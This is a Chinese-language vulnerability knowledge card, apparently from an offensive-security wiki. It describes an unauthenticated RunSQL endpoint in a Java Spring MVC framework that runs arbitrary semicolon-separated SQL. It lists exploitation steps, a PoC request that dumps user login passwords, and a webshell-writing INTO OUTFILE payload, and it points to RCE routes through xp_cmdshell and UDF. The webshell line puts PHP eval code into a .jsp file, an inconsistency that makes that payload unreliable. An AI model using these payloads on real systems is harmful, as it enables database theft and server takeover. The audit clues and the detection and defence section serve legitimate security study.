---
id: web-generic-sqli-whitelisted-runsql-endpoint-unauth-arbitrary-sql
title: 拦截器白名单里的 RunSQL 接口：datasource/db/sqlinfo 全可控，未登录按分号拆分逐条执行任意 SQL
type: scenario
domain: web
path: web/generic/sqli
technique: whitelisted-runsql-endpoint-unauth-arbitrary-sql
tags:
- java
- spring-mvc
- sqli
- unauthorized
- sql-console
- code-audit
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1031
  verified_at: '2026-12-10T07:42:38+08:00'
  notes: 已对照原文 40 图逐条核对（重点 img07-11 白名单、img16 RunSQL）：AllHandlerInterceptor.isSystemNoStateFunction 白名单含 upload/RunSQL；RunSQL 从 HashMap 取 datasource/db/sqlinfo/userid/isLimit，sqlinfo split(";") 后逐条 sql.length()>6 执行 select DATABASE()、USE db、sql.substring(0,6) 分类执行，未授权任意 SQL 成立；已修正指向被 reject 草稿的悬空 wiki 链接为实际合并卡 ID；无 sources/URL/文章ID
url: /docs/web/generic/sqli/web-generic-sqli-whitelisted-runsql-endpoint-unauth-arbitrary-sql/
draft: false
kb_aliases:
- RunSQL 任意 SQL
- 白名单 SQL 控制台
- sqlinfo 分号拆分执行
- 未授权 SQL 执行接口
- Java 审计 RunSQL
---

## 一句话结论

某 Java 框架把 `RunSQL` 方法加进拦截器的「无需登录」白名单，而 `@RequestMapping("/RunSQL")` 的控制器直接从请求参数取 `datasource`、`db`、`sqlinfo`、`userid`、`isLimit`，把 `sqlinfo` 按 `;` 拆成多条语句逐条执行（`USE <db>` 切换库后按语句首 6 字符判断类型并执行）——未登录攻击者只要知道数据库名，即可通过该接口执行任意 SQL：拖库、改数据、写文件（FILE 权限）甚至配合数据库特性 RCE。

## 原理

- **白名单放行**：`AllHandlerInterceptor` 的 `isSystemNoStateFunction` 方法名白名单包含 `RunSQL`（注释“执行SQL方法”），命中直接 `return true`，不校验 `zuser` session。
- **参数全可控**：
  ```java
  @RequestMapping("/RunSQL")
  public @ResponseBody Result RunSQL(@RequestParam HashMap<String,String> bean) {
      String datasource = bean.get("datasource");
      String db = bean.get("db");
      String sqlinfo = bean.get("sqlinfo");
      String userid = bean.get("userid");
      String isLimit = bean.get("isLimit");
      String[] sqls = sqlinfo.split(";");
      for (String sql : sqls) {
          if (sql.length() > 6) {
              String now_db = getSqlConsoleSqlSession(datasource).selectOne("selectone","SELECT DATABASE() db;");
              if (!db.equals(now_db)) getSqlConsoleSqlSession(datasource).update("update","USE "+db);
              // 按 sql 前 6 字符判断 select/update/delete/insert 后执行
          }
      }
  }
  ```
- **为什么危险**：这是把数据库控制台直接暴露成 HTTP 接口——没有语句白名单、没有权限校验、没有参数化；`sqlinfo` 可一次携带多条语句（分号拆分），`db` 切换目标库。攻击者能读任意表（管理员口令、配置）、改数据、在 FILE 权限下 `INTO OUTFILE` 写 Web 目录，或在 MySQL 上经 `general_log`/UDF、在 MSSQL 上经 `xp_cmdshell` 进一步 RCE。
- **前置信息**：需要知道数据库名（`db` 参数参与 `USE` 判断）。数据库名常可从报错、其它接口（如登录/报表的 SQL 异常）、源码/配置文件泄露获得；原文审计环境为 `zzcaigou`。
- **审计线索**：拦截器白名单中名字带 `Run/SQL/Exec/Upload` 的方法优先看；`@RequestParam HashMap` 整体接收参数、内部 `split(";")`、`USE ` 拼接都是强信号。

## 触发条件

- 目标使用该框架且 `RunSQL` 在拦截器白名单中（未授权可达）。
- 攻击者知道目标数据库名（或可枚举/从错误信息获取）。
- 数据库账号具备相应权限（读表；写文件需 FILE/`secure_file_priv` 允许）。
- 接口未被网关限制来源或方法。

## 利用步骤

1. 不带会话请求 `/RunSQL`，确认未跳转登录（白名单生效）。
2. 传 `datasource`（默认数据源名，可从配置/报错推断）、`db=<数据库名>`、`sqlinfo=select ...`，先执行 `select database()`/`select user()` 验证。
3. 读敏感表（管理员/用户表、配置表），或 `select ... into outfile '/path/shell.jsp'`（FILE 权限 + `secure_file_priv` 允许）写 webshell。
4. 需要命令执行时按数据库类型扩展：MySQL `general_log`/UDF、MSSQL `xp_cmdshell`、Oracle `dbms_xmlquery` 等（以权限为准）。
5. 修改/删除数据时同样经该接口提交多条语句（分号分隔）。

## PoC

```http
POST /RunSQL HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

datasource=default&db=zzcaigou&sqlinfo=select database();select user();select zid,user_id,login_password from z_user limit 5;&userid=1&isLimit=0
```

```text
# 写文件（需 FILE 权限且 secure_file_priv 允许）
sqlinfo=select '<?php @eval($_POST[1]);?>' into outfile '/usr/local/tomcat/webapps/ROOT/shell.jsp';
```

## 变体与关联

- 变体：`sqlinfo` 的分号拆分也可用于堆叠注入式批量操作；`datasource` 在多数据源系统里可切换不同库。
- 关联：[[web-generic-file-upload-spring-temppath-original-filename-traversal-jsp]]（同文另一白名单方法）；数据库写文件/UDF 细节见既有 MySQL/MSSQL 提权卡。
- 边界：`RunSQL` 不在白名单（需登录且无弱口令）、`db` 名未知且不可枚举、数据库账号低权限且 `secure_file_priv` 限制写文件时，危害降为越权数据访问。

## 检测与防御

- 检测：`/RunSQL` 请求出现 `select ... into outfile`、`xp_cmdshell`、`general_log`、多语句分号、`db=` 切换；接口被非管理来源调用；数据库出现异常 `USE`/`OUTFILE` 语句。
- 防御：删除/下线该调试接口；如需保留，必须强鉴权 + 语句白名单 + 只读账号 + 禁用多语句；数据库账号最小权限、`secure_file_priv` 指向非 Web 目录；拦截器白名单不可作为鉴权边界。
